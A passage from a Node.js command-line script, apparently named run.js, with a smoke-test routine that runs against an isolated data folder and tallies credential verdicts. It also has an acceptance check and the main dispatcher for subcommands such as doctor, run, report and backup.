  a.take = String(rows);
  a.workers = '1';
  if (!a.mock) a.mock = true;
  if (a.real) delete a.mock;
  // Own data root: a smoke run never touches the production ledger, and starts clean so
  // the row count proves a real pass rather than "everything was already terminal".
  a.data = path.join('data', 'smoke');
  a.runs = path.join('runs', 'smoke');
  try { fs.rmSync(path.join(ROOT, a.data), { recursive: true, force: true }); } catch (e) {}

  const code = await cmdRun(['run', ...flatten(a)]);
  if (code !== EXIT.OK) return code;

  const cfg = applyOverrides(load(argv), a);
  const ledger = new Ledger({ dir: cfg.paths.data });
  const source = ingest(path.resolve(ROOT, a.source));
  const view = build({ ledger, source });
  const tokfail = view.creds.filter(c => c.verdict === CODE.TOKFAIL).length;
  const pending = view.creds.filter(c => c.verdict === 'pending').length;
  const unresolvedTooHigh = view.unresolved > Number(a['max-unknown'] || 1);
  const ok = view.total >= Math.min(rows, source.rows.length) && pending === 0 && tokfail === 0 && !unresolvedTooHigh;
  process.stdout.write(`${JSON.stringify({ smoke: ok ? 'PASS' : 'FAIL', rows: view.total, counts: view.counts, tokfail, pending, unresolved: view.unresolved, hash: view.hash }, null, 2)}\n`);
  return ok ? EXIT.OK : EXIT.PARTIAL;
}

function flatten(o) {
  const out = [];
  for (const [k, v] of Object.entries(o)) {
    if (k === '_') continue;
    if (v === true) out.push(`--${k}`);
    else out.push(`--${k}`, String(v));
  }
  return out;
}

async function cmdAcceptance(argv) {
  const a = args(argv);
  const cfg = load(argv);
  const offline = !a.real;
  const doc = await doctor(cfg, { noPool: offline, noChrome: offline, noDisk: offline });
  if (!doc.ok) { process.stdout.write(`${JSON.stringify({ step: 'doctor', ok: false, fails: doc.fails }, null, 2)}\n`); return EXIT.PREFLIGHT; }
  const code = await cmdSmoke(argv);
  process.stdout.write(`${JSON.stringify({ step: 'acceptance', ok: code === EXIT.OK, exit: code }, null, 2)}\n`);
  return code;
}

// --- main -------------------------------------------------------------------
async function main() {
  const argv = process.argv.slice(2);
  const cmd = argv[0] || 'status';
  try { checkArgs(args(argv.slice(1))); } catch (e) { process.stderr.write(`${e.message}\n`); return EXIT.CONFIG; }
  switch (cmd) {
    case 'doctor': return cmdDoctor(argv.slice(1));
    case 'run': return cmdRun(argv.slice(1));
    case 'report': return cmdReport(argv.slice(1));
    case 'status': return cmdStatus(argv.slice(1));
    case 'maintain': return cmdMaintain(argv.slice(1));
    case 'db': return cmdDb(argv.slice(1));
    case 'gate': return cmdGate(argv.slice(1));
    case 'gc': return cmdGc(argv.slice(1));
    case 'backup': return cmdBackup(argv.slice(1));
    case 'smoke': return cmdSmoke(argv.slice(1));
    case 'acceptance': return cmdAcceptance(argv.slice(1));
    default:
      process.stderr.write(`usage: run.js <doctor|run|report|status|maintain|db|smoke|acceptance> [flags]\n`);
      return EXIT.CONFIG;
  }
}

main().then(code => { process.exitCode = code; }).catch(e => {
  process.stderr.write(`${e && e.stack || e}\n`);
  process.exitCode = EXIT.PARTIAL;
});
